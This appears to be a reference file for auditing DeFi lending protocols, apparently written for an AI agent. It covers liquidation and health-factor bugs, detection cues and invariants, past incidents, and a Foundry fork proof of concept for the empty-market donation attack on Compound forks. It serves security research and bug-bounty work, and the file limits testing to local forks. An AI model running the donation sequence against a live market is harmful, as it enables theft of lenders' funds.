---
name: lending_liquidation
description: "Lending and borrowing protocol bugs: health-factor math, liquidation incentives, bad debt, blocked liquidations, interest models, empty-market donation attacks on Compound forks, fork deltas; Foundry fork PoCs."
---

# Lending and Liquidation

A lending market is solvent only while every position can be liquidated profitably before its collateral drops below its debt. Bugs here either (a) let an attacker borrow more than the collateral is worth (theft), (b) make positions impossible or unprofitable to liquidate (bad debt, protocol insolvency), or (c) let a liquidator take more than the penalty allows (user theft). Real = funds leave the protocol or lenders cannot be made whole. Noise = admin-only parameter mistakes, a liquidation that is merely unprofitable at dust size, "oracle could be wrong" with no concrete path.

Related: `oracle_manipulation` (price feeds), `vault_share_accounting` (share math, donation/inflation), `mev_frontrunning_dos` (frontrun repay/liquidate), `token_integration` (fee-on-transfer, rebasing, ERC777 collateral), `defi_exploits` (flash-loan capital table).

## Where it hides

| Area | What to read |
|---|---|
| Collateral/borrow accounting | `borrowBalanceStored` vs `borrowBalanceCurrent`, index-based debt (`borrowIndex`, `scaledDebt`), `accrueInterest` ordering, rounding direction on mint/redeem/borrow/repay |
| Health factor | `getAccountLiquidity`, `healthFactor`, LTV vs liquidation threshold, per-asset caps, decimals normalisation, oracle staleness |
| Liquidation | `liquidateBorrow`, `liquidationCall`, `seize`, close factor, liquidation bonus, partial vs full, auction/Dutch-auction variants |
| Bad debt | what happens when collateral < debt: socialised loss, reserve absorption, `writeOff`, `badDebt` bookkeeping |
| Interest model | `getBorrowRate`, `utilizationRate`, kinks, per-block vs per-second, jump multipliers, rate caps |
| Market listing | `_supportMarket`, `_setCollateralFactor`, `enterMarkets`, `exitMarket`, new/empty markets, isolation mode, supply/borrow caps |
| Flash loans | fee accounting, reentrancy during callback, `flashLoan` that mints premium into reserves |
| Admin/pause | `pause`, `setPaused`, `whenNotPaused` applied asymmetrically to repay vs liquidate |

Fork family matters: Compound v2 (cTokens, `exchangeRate`), Aave v2/v3 (aTokens, scaled balances, eMode, isolation), Morpho Blue (isolated markets, shares/assets, no oracle fallback), Euler v1 (soft liquidation, eTokens/dTokens, `donateToReserves`), Silo/Fraxlend/Radiant forks. Diff the fork against upstream — bugs live in the delta (changed rounding, removed checks, new collateral types).

## Detection

Grep/Slither cues:
```bash
grep -rnE "liquidat|seize|closeFactor|healthFactor|liquidationThreshold|badDebt|exchangeRate(Stored|Current)?|borrowIndex" src/
grep -rnE "whenNotPaused|paused\(\)|onlyWhenNotPaused" src/ | grep -iE "repay|liquidat|redeem|withdraw"
slither . --detect divide-before-multiply,incorrect-equality,reentrancy-eth,unchecked-transfer
slither . --print function-summary | grep -iE "liquidat|borrow|repay"
```

Invariants to check (write them as Echidna/Medusa/Foundry invariants):
- Sum of user debts <= total borrows <= total supplied + reserves; `totalBorrows` never decreases except by repay/liquidate/write-off.
- A position with HF >= 1 cannot be liquidated; HF < 1 can always be liquidated (no revert path, including pause/blacklist/oracle failure).
- Liquidator profit <= (bonus % of repaid debt); borrower loses no more than debt repaid + bonus.
- After liquidation of a healthy-by-math position the HF strictly improves (no liquidation that leaves HF lower — partial-liquidation loops).
- Mint -> redeem, supply -> withdraw round trips never return more than deposited (rounding favours the protocol).
- Interest accrues monotonically; `accrueInterest` is called before every state read that uses borrow balances.

Signal -> meaning:

| Signal | Meaning |
|---|---|
| `redeem`/`withdraw` computes shares with `mulDiv` rounding down for amount-in | attacker burns fewer shares than assets taken: inflate/round-1-wei drain |
| `exchangeRate = (cash + borrows - reserves) / totalSupply` with `totalSupply == 0` allowed to be tiny | empty-market donation attack |
| `liquidate` callable by `msg.sender == borrower` with bonus paid | self-liquidation extracts bonus from the pool / reserves |
| bonus applied to full collateral, not capped by borrower collateral | liquidator can seize more than exists; revert when collateral is small = unliquidatable |
| `repay` has `whenNotPaused`, `liquidate` does not (or reverse) | borrower cannot save position / liquidators blocked |
| oracle call `getPrice(asset)` reverts on 0, stale, or sequencer down inside liquidation | one bad feed freezes all liquidations (or all positions of that asset) |
| `try/catch` swallowing oracle failure and using price 0 or last price | free borrows or free liquidations |
| collateral transfer to a blacklisted/reverting address (USDC blacklist, ERC777 hook, `receive` reverting) in liquidation path | borrower makes themself unliquidatable |
| `for (i < userAssets.length)` over unbounded list in health check | gas DoS: borrower enters many markets until liquidation OOGs |
| flash-loan fee `amount * fee / 10000` with small amounts | fee rounds to 0: free flash loans, enabling cheap manipulation |

False-positive filters: is the "stale oracle" case covered by a documented fallback? Is the rounding loss < 1 wei of the smallest unit with no amplification (needs a loop or donation to be real)? Is the market listed at all (admin must add it) — empty-market issues need a path where the market is created during the attacker's window. Is liquidation "blocked" only for an admin-paused market, with documented intent? Pause DoS is real only when users are harmed asymmetrically (cannot repay but can be liquidated).

## Exploitation shapes

### 1. Empty-market donation / exchange-rate inflation (Compound v2 forks)
New cToken market with `totalSupply == 0`: attacker mints 1-2 wei of cTokens, donates underlying directly to the market, which inflates `exchangeRate`. With the donated cash counted as collateral, the attacker borrows other assets from other markets; rounding in `redeemUnderlying` lets them pull back the donation while burning fewer cTokens than should be required, leaving collateral that is worth nothing.

Vulnerable pattern:
```solidity
// exchangeRate uses live balance, so donations move it
uint cash = getCashPrior();                       // underlying.balanceOf(this)
exchangeRate = (cash + totalBorrows - totalReserves) * 1e18 / totalSupply;
// redeemUnderlying: redeemTokens = redeemAmount * 1e18 / exchangeRate  -> rounds DOWN
```
Fix: seed the market (mint and burn dead shares) before setting `collateralFactor > 0`; round redeemTokens up; set collateral factor in a separate step after the market is non-empty; use internal accounting instead of `balanceOf`.

Check: is there any market created/being created where `totalSupply` is 0 or tiny, and is `_setCollateralFactor` nonzero while empty? Is the timelock queueing "create market" and "set collateral factor" as separate transactions (anyone can sandwich between them)?

## Foundry fork PoC template

```solidity
// forge test --fork-url $RPC --fork-block-number N -vvv
import "forge-std/Test.sol";
interface IMarket { function mint(uint) external returns (uint); function redeemUnderlying(uint) external returns (uint);
  function borrow(uint) external returns (uint); function exchangeRateStored() external view returns (uint); }
interface IComptroller { function enterMarkets(address[] calldata) external returns (uint[] memory);
  function _setCollateralFactor(address, uint) external returns (uint); }
contract EmptyMarketDonation is Test {
  IMarket cNew = IMarket(0x...); IERC20 und; address attacker = makeAddr("attacker");
  function test_donation() public {
    deal(address(und), attacker, 2_000_000e18);
    vm.startPrank(attacker);
    und.approve(address(cNew), type(uint).max);
    cNew.mint(2);                                   // 2 wei of cTokens
    und.transfer(address(cNew), 1_000_000e18);      // donate: exchangeRate inflated
    emit log_uint(cNew.exchangeRateStored());
    address[] memory m = new address[](1); m[0] = address(cNew);
    comptroller.enterMarkets(m);
    uint before = und2.balanceOf(attacker);
    IMarket(cOther).borrow(cOther_cash);            // borrow against inflated collateral
    assertGt(und2.balanceOf(attacker), before);
    cNew.redeemUnderlying(1_000_000e18 - 1);        // rounding: burns 1 cToken, gets donation back
    vm.stopPrank();
  }
}
```
Liquidation PoC: fork, `vm.mockCall` or move a Chainlink feed with `vm.store`/`vm.warp` on the fork only, then call `liquidate` and assert liquidator profit <= bonus, borrower loss <= debt*(1+bonus), and that liquidation reverts/succeeds in the claimed DoS case. For flash capital see `defi_exploits`.

## Variants and edge cases

- **Solidity/EVM**: <0.8 unchecked math in forks of Compound v2 (0.5.x) — multiplication overflows in `exchangeRate`; `decimals()` as `uint8` truncation in price scaling.
- **L2**: sequencer-uptime feed required (Chainlink L2 Sequencer feed + grace period) — without it liquidations fire against stale prices right after sequencer restart; block-time constants wrong; `block.number` on Arbitrum is L1-ish.
- **Fork deltas**: Aave v3 eMode ratios; isolation-mode debt ceiling; Morpho Blue has no oracle fallback and `lltv` per market (bad debt realised via `liquidate` with `seizedAssets` rounding); Euler v1 soft-liquidation discount grows with debt/collateral ratio and `donateToReserves` skipped a health check after reducing eToken balance; Radiant/Compound forks inherit cToken `redeem` round-down.
- **OpenZeppelin**: ERC4626 vault collateral inherits first-depositor inflation unless OZ >= 4.9 virtual offset / 5.x decimals offset is used; check which version the fork pins.
- **Rebasing / yield tokens as collateral** (stETH, aTokens, wstETH): 1-2 wei transfer rounding, share vs balance accounting on liquidation seize.

## Tooling in the sandbox

```bash
forge test --fork-url $RPC --fork-block-number N -vvv --match-test test_donation
forge test --fork-url $RPC --match-contract Invariant -vvv        # invariant_ tests, handler-based
slither . --exclude-dependencies --detect divide-before-multiply,unused-return,reentrancy-eth
echidna . --contract LendingInvariants --config echidna.yaml      # properties: no profit from mint/redeem loop
medusa fuzz                                                       # same harness, parallel
halmos --contract LendingSpec --function check_roundtrip          # symbolic: redeem(mint(x)) <= x
cast call $CTOKEN "exchangeRateStored()(uint256)" --rpc-url $RPC  # read-only on-chain recon
cast call $COMPTROLLER "getAccountLiquidity(address)(uint,uint,uint)" $USER --rpc-url $RPC
```
Never send a transaction to a live chain; fork only (anvil `--fork-url`, `vm.createSelectFork`).

## Proof standard and triage reality

Show on a fork: starting balances, the exploit sequence, ending balances (profit in USD or protocol insolvency = `totalBorrows` > assets), and that preconditions are reachable without admin keys. For DoS-of-liquidation, show a position with HF < 1 that `liquidate` cannot close and the quantified bad debt that accrues. Severity: direct theft or insolvency = High/Critical; blocking liquidation with realistic bad debt = High/Medium; liquidation unprofitable at dust only = Low/informational. Common invalid reasons: admin must misconfigure (zero collateral factor on a funded market, privileged `pause`), oracle-failure scenarios the docs say are out of scope, attack costs exceed profit, tokens not in scope, "known issue" in the audit report, requires the victim to approve. Immunefi often requires a working PoC against a fork at a given block; Sherlock/C4 judge on realistic impact and likelihood — a precondition like "market must be empty" is accepted only if the market is actually being listed (e.g. a pending governance proposal).

## Tells from real findings

- **Sonne Finance, empty-market donation** — Compound v2 fork on Optimism; a governance proposal to list the VELO market was executed as separate timelock actions (create market, then set collateral factor), so the attacker donated into the empty market between them and rounding in `redeemUnderlying` let them pull the money back (Incident: Sonne Finance, May 2024, ~$20M lost; post-mortem by Sonne, Halborn and Neptune Mutual explainers).
- **Hundred Finance, empty hWBTC market** — flash-loaned WBTC donated into an empty hToken market inflated the exchange rate, borrow against it, and redeem rounded so 1 wei of hTokens returned the donation (Incident: Hundred Finance, 2023-04-15, ~$7M lost).
- **Euler v1, `donateToReserves` without a health check** — `donateToReserves` lacked a liquidity/health check; the attacker flash-loaned, minted leveraged eTokens/dTokens, donated eTokens to reserves so the account became insolvent without any check, then liquidated their own account from a second account at the soft-liquidation discount (Omniscia, Zellic, ImmuneBytes post-mortems). The function came from eIP-14 (July 2022) (Incident: Euler Finance, 2023-03-13, ~$197M lost, most later returned).
- **Refinance resets seizure timer, Beedle** — a refinance resets `auctionStartTimestamp` to `type(uint256).max`, cancelling any running auction so `seizeLoan` fails; repeatable (Codehawks 2023-07 Beedle #262 "refinance … DoS on seizeLoan").
- **Pause asymmetry** — repay has `whenNotPaused` while liquidation finalisation does not, so borrowers cannot save a position while it is liquidated, and grace periods keep ticking (Codehawks 2025-02 RAAC, repay-paused/finalizeLiquidation submissions, e.g. #2433; some duplicates were validated, others invalidated as "design choice", so judging was split; #2612 not checked).
- **Liquidation front-run via self-liquidation, Aloe** — self-liquidating with a huge `strain` leaves the position unhealthy but clears the liquidation timer, letting the borrower front-run any real liquidation and so accrue bad debt (Sherlock 2023-10 Aloe judging #29, https://github.com/sherlock-audit/2023-10-aloe-judging/issues/29).
- **Dust positions block liquidation, Particle** — an LP supplied outside the active Uniswap V3 range holds one token, so closing or liquidating it needs a swap; a griefer opens a long position with dust (passing `marginFrom` = 1, leaving zero `tokenFromPremium`) so the liquidation swap reverts and the position stays stuck (Code4rena 2023-12 Particle #9 "Providing LP outside of active range is prone to DoS"; mechanism confirmed, final severity not confirmed; issue #30 not verified and dropped).
- **Unbounded position count / gas DoS** — many small positions make liquidation run out of gas; mitigated by a minimum position size (Cyfrin blog on liquidation vulnerabilities).

## Reference files

Longer material moved out of this file word for word. Load one when you need it, e.g. `references/exploitation_shapes.md`:

- `references/exploitation_shapes.md` — the rest of "Exploitation shapes": 2. Self-liquidation and bonus extraction; 3. Liquidation blocking (DoS keeps bad positions alive); 4. Bad debt and partial-liquidation loops; 5. Interest-rate model errors; 6. Isolated vs cross-margin mistakes; 7. Flash-loan fee accounting; 8. Collateral/borrow accounting.
